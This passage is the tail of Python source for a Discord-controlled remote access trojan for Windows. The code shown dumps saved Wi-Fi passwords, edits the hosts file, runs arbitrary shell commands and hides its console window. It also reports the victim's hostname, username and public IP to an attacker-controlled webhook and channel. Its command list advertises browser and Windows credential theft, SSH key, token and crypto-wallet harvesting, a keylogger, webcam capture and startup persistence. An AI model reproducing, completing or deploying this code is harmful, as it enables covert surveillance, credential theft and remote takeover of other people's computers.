            response = "📶 **Wi-Fi Profiles:**\n" + "\n".join(profiles[:20])
        except:
            response = "❌ Could not get Wi-Fi profiles."
    
    elif cmd == "wifipass":
        if not args:
            response = "⚠️ Usage: !wifipass <SSID>"
        else:
            try:
                result = subprocess.run(['netsh', 'wlan', 'show', 'profile', args[0], 'key=clear'], capture_output=True, text=True)
                for line in result.stdout.split('\n'):
                    if 'Key Content' in line:
                        password = line.split(':')[1].strip()
                        response = f"🔑 Password for `{args[0]}`: `{password}`"
                        break
                else:
                    response = f"❌ No password found for `{args[0]}`"
            except:
                response = f"❌ Could not get password for `{args[0]}`"
    
    elif cmd == "scan":
        try:
            ip_range = args[0] if args else "192.168.1.0/24"
            result = run_cmd(f'ping -n 4 {ip_range.split("/")[0]}')
            response = f"🔍 Ping scan of {ip_range}:\n```\n{result[:1000]}\n```"
        except:
            response = "❌ Network scan failed."
    
    elif cmd == "netstat":
        result = run_cmd('netstat -an')
        response = f"📊 **Network Connections:**\n```\n{result[:1500]}\n```"
    
    elif cmd == "dns_flush":
        result = run_cmd('ipconfig /flushdns')
        response = f"🔄 DNS Cache Flushed:\n```\n{result[:500]}\n```"
    
    elif cmd == "hosts_add":
        if len(args) < 2:
            response = "⚠️ Usage: !hosts_add <domain> <ip>"
        else:
            try:
                with open(r'C:\Windows\System32\drivers\etc\hosts', 'a') as f:
                    f.write(f"\n{args[1]} {args[0]}")
                response = f"✅ Added to hosts: {args[0]} → {args[1]}"
            except:
                response = "❌ Could not modify hosts file (run as admin)."
    
    elif cmd == "hosts_remove":
        if not args:
            response = "⚠️ Usage: !hosts_remove <domain>"
        else:
            try:
                with open(r'C:\Windows\System32\drivers\etc\hosts', 'r') as f:
                    lines = f.readlines()
                with open(r'C:\Windows\System32\drivers\etc\hosts', 'w') as f:
                    for line in lines:
                        if args[0] not in line:
                            f.write(line)
                response = f"✅ Removed from hosts: {args[0]}"
            except:
                response = "❌ Could not modify hosts file (run as admin)."
    
    # ============================================================
    # SYSTEM CONTROL (existing)
    # ============================================================
    elif cmd == "lock":
        try:
            import ctypes
            ctypes.windll.user32.LockWorkStation()
            response = "🔒 Workstation locked."
        except:
            response = "❌ Could not lock workstation."
    
    elif cmd == "shutdown":
        threading.Timer(10, lambda: os.system('shutdown /s /t 1')).start()
        response = "💻 System shutting down in 10 seconds..."
    
    elif cmd == "restart":
        threading.Timer(10, lambda: os.system('shutdown /r /t 1')).start()
        response = "🔄 System restarting in 10 seconds..."
    
    elif cmd == "logout":
        threading.Timer(5, lambda: os.system('shutdown /l')).start()
        response = "🚪 Logging out in 5 seconds..."
    
    elif cmd == "sleep":
        threading.Timer(5, lambda: os.system('rundll32.exe powrprof.dll,SetSuspendState 0,1,0')).start()
        response = "💤 System sleeping in 5 seconds..."
    
    elif cmd == "volume":
        if not args:
            response = "⚠️ Usage: !volume <0-100>"
        else:
            try:
                vol = max(0, min(100, int(args[0])))
                import ctypes
                ctypes.windll.winmm.waveOutSetVolume(0, (vol << 16) | vol)
                response = f"🔊 Volume set to {vol}%"
            except:
                response = "❌ Could not set volume."
    
    elif cmd == "mute":
        try:
            import ctypes
            ctypes.windll.winmm.waveOutSetVolume(0, 0)
            response = "🔇 System muted."
        except:
            response = "❌ Could not mute."
    
    elif cmd == "wallpaper":
        if not args:
            response = "⚠️ Usage: !wallpaper <image_path>"
        else:
            try:
                import ctypes
                ctypes.windll.user32.SystemParametersInfoW(20, 0, args[0], 0)
                response = f"🖼️ Wallpaper set to: {args[0]}"
            except:
                response = "❌ Could not set wallpaper."
    
    elif cmd == "wallpaper_random":
        try:
            from PIL import Image
            color = random.choice(['red', 'blue', 'green', 'yellow', 'purple', 'orange', 'pink'])
            img = Image.new('RGB', (1920, 1080), color=color)
            temp_path = os.path.join(tempfile.gettempdir(), 'random_wallpaper.jpg')
            img.save(temp_path)
            import ctypes
            ctypes.windll.user32.SystemParametersInfoW(20, 0, temp_path, 0)
            response = f"🖼️ Wallpaper set to random {color} background."
        except:
            response = "❌ Could not set random wallpaper."
    
    elif cmd == "brightness":
        if not args:
            response = "⚠️ Usage: !brightness <0-100>"
        else:
            try:
                brightness = max(0, min(100, int(args[0])))
                response = f"☀️ Brightness set to {brightness}% (simulated)"
            except:
                response = "❌ Could not set brightness."
    
    # ============================================================
    # MISC (existing)
    # ============================================================
    elif cmd == "calc":
        try:
            result = eval(' '.join(args))
            response = f"🧮 Result: {result}"
        except:
            response = "❌ Invalid calculation."
    
    elif cmd in ["exit", "quit"]:
        response = "👋 Shutting down..."
        running = False
        return response, embed_fields, files
    
    elif cmd == "clear":
        os.system('cls' if os.name == 'nt' else 'clear')
        response = "🧹 Screen cleared on device."
    
    elif cmd == "history":
        if command_history:
            response = "📜 **Command History:**\n" + "\n".join(command_history[-20:])
        else:
            response = "No history."
    
    elif cmd == "battery":
        try:
            import psutil
            battery = psutil.sensors_battery()
            if battery:
                response = f"🔋 Battery: {battery.percent}% {'(Charging)' if battery.power_plugged else '(Discharging)'}"
            else:
                response = "❌ No battery detected."
        except:
            response = "❌ Could not get battery info."
    
    elif cmd in ["exec", "cmd"]:
        if not args:
            response = "⚠️ Usage: !exec <command>"
        else:
            try:
                result = run_cmd(' '.join(args))
                response = f"📟 **Command output:**\n```\n{result[:1900]}\n```"
            except:
                response = f"❌ Execution failed."
    
    # ============================================================
    # FALLBACK
    # ============================================================
    else:
        try:
            result = run_cmd(cmd + ' ' + ' '.join(args) if args else cmd)
            response = f"📟 **Command output:**\n```\n{result[:1900]}\n```"
        except:
            response = f"❌ Unknown command: {cmd}. Type `!help` for commands."
    
    command_history.append(f"{cmd} {' '.join(args)}")
    return response, embed_fields, files

# ================================================================
# COMMAND REGISTRY — FULL LIST
# ================================================================
CMD_DICT = {
    # System
    "help": "Show all commands",
    "info": "System information",
    "sysinfo": "Detailed system information",
    "ip": "Public IP address",
    "uptime": "System uptime",
    "ping": "Check latency",
    "whoami": "Current user",
    "date": "Current date/time",
    "env": "Environment variables",
    "ps": "List processes",
    "tasklist": "List processes (alias)",
    "kill": "Terminate a process by PID",
    
    # Credentials (NEW)
    "passwords_all": "Dump all passwords (Wi-Fi, Windows, browsers)",
    "all_passwords": "Alias for passwords_all",
    "password": "Alias for passwords_all",
    "passwords": "Alias for passwords_all",
    "wifi_all": "Dump all saved Wi-Fi passwords",
    "wifipass": "Get password for a specific SSID",
    "windows_creds": "List Windows saved credentials",
    "credential_manager": "Alias for windows_creds",
    "browser_pass": "Extract browser passwords (Chrome/Edge)",
    "browser_passwords": "Alias for browser_pass",
    "googlepass": "Extract Google/Chrome passwords",
    "chrome_pass": "Extract Chrome passwords",
    "edge_pass": "Extract Edge passwords",
    "firefox_pass": "Extract Firefox passwords (placeholder)",
    "ssh_keys": "Find SSH keys",
    "cryptopass": "Find crypto wallet files",
    "crypto_wallets": "Alias for cryptopass",
    "api_tokens": "Find API tokens in files",
    "tokens": "Alias for api_tokens",
    "discord_token": "Search for Discord tokens",
    "aws_keys": "Search for AWS access keys",
    "env_secrets": "Check environment variables for secrets",
    "registry_creds": "Check registry for saved credentials",
    
    # File
    "ls": "List directory contents",
    "dir": "List directory contents (alias)",
    "cd": "Change directory",
    "pwd": "Current directory",
    "cat": "Read file content",
    "type": "Read file content (alias)",
    "download": "Download a file from URL",
    "upload": "Upload a file to Discord",
    "delete": "Delete file or directory",
    "rm": "Delete file or directory (alias)",
    "move": "Move file or directory",
    "mv": "Move file or directory (alias)",
    "copy": "Copy file or directory",
    "cp": "Copy file or directory (alias)",
    "find": "Search for a file",
    "search": "Search for a file (alias)",
    "mkdir": "Create a directory",
    "rmdir": "Remove a directory",
    "rename": "Rename a file or directory",
    
    # Process
    "start": "Start a program",
    "run": "Start a program (alias)",
    "taskkill": "Terminate all processes by name",
    
    # Screenshot & Webcam
    "screenshot": "Capture screenshot",
    "webcam": "Capture webcam photo",
    
    # Keylogger
    "keylog_start": "Start keylogger (requires pynput)",
    "keylog_stop": "Stop keylogger",
    "keylog_get": "Get captured keystrokes",
    
    # Clipboard
    "clipboard": "Read clipboard",
    "clipboard_set": "Set clipboard text",
    "clipboard_clear": "Clear clipboard",
    "clipboard_watch": "Start clipboard watcher",
    "clipboard_log": "Show clipboard history",
    
    # Registry
    "reg_read": "Read registry value",
    "reg_write": "Write registry value",
    "reg_delete": "Delete registry value",
    
    # Persistence
    "startup": "Add to Windows Startup",
    "persist": "Add to Windows Startup (alias)",
    "uninstall": "Remove from startup",
    "scheduled_task": "Create scheduled task on login",
    
    # Network
    "wifi": "List Wi-Fi profiles",
    "wifipass": "Get Wi-Fi password (SSID required)",
    "scan": "Ping scan a network range",
    "netstat": "Show network connections",
    "dns_flush": "Flush DNS cache",
    "hosts_add": "Add entry to hosts file",
    "hosts_remove": "Remove entry from hosts file",
    
    # System Control
    "lock": "Lock workstation",
    "shutdown": "Shutdown system",
    "restart": "Restart system",
    "logout": "Logout user",
    "sleep": "Sleep system",
    "volume": "Set system volume (0-100)",
    "mute": "Mute system volume",
    "wallpaper": "Set wallpaper (image path)",
    "wallpaper_random": "Set random colored wallpaper",
    "brightness": "Set brightness (0-100, simulated)",
    
    # Pranks
    "speak": "Text to speech",
    "scream": "Play loud beeps",
    "popup": "Show popup message",
    "typing": "Type text (simulate keyboard)",
    "cursor_chaos": "Move cursor randomly",
    "open_websites": "Open multiple websites",
    "notify": "Send system notification",
    "matrix": "Open Matrix style CMD",
    
    # Misc
    "open": "Open URL in browser",
    "calc": "Evaluate mathematical expression",
    "exit": "Exit script",
    "quit": "Exit script (alias)",
    "clear": "Clear console",
    "history": "Show command history",
    "battery": "Show battery status",
    "exec": "Execute system command",
    "cmd": "Execute system command (alias)"
}

# ================================================================
# DISCORD BOT EVENTS
# ================================================================
@bot.event
async def on_ready():
    print(f"✅ Logged in as {bot.user}")
    # Only send webhook on startup (optional)
    send_webhook(f"🟢 **DEVICE CONNECTED**\n💻 {hostname}\n👤 {username}\n🌐 {get_public_ip()}")
    channel = bot.get_channel(COMMAND_CHANNEL_ID)
    if channel:
        await channel.send(f"🟢 **DEVICE CONNECTED**\n💻 {hostname}\n👤 {username}\n🌐 {get_public_ip()}")

@bot.event
async def on_message(message):
    if message.author == bot.user:
        return
    if message.channel.id != COMMAND_CHANNEL_ID:
        return
    
    content = message.content.strip()
    if not content.startswith('!'):
        return
    
    parts = content[1:].split(' ')
    cmd = parts[0].lower()
    args = parts[1:] if len(parts) > 1 else []
    
    try:
        response, embed_fields, files = handle_command(cmd, args)
        if response:
            # Only send to Discord channel (webhook is silenced)
            if files:
                file_obj = files['file']
                filename = os.path.basename(file_obj[0])
                discord_file = discord.File(file_obj[1], filename=filename)
                embed = discord.Embed(
                    title="📷 Image",
                    description=response,
                    color=0x00ff88
                )
                embed.set_image(url=f"attachment://{filename}")
                await message.channel.send(embed=embed, file=discord_file)
            else:
                await message.channel.send(response)
    except Exception as e:
        await message.channel.send(f"❌ Error: {str(e)}")

# ================================================================
# RUN
# ================================================================
if __name__ == "__main__":
    if sys.platform == 'win32':
        try:
            import ctypes
            ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
        except:
            pass
    bot.run(DISCORD_BOT_TOKEN)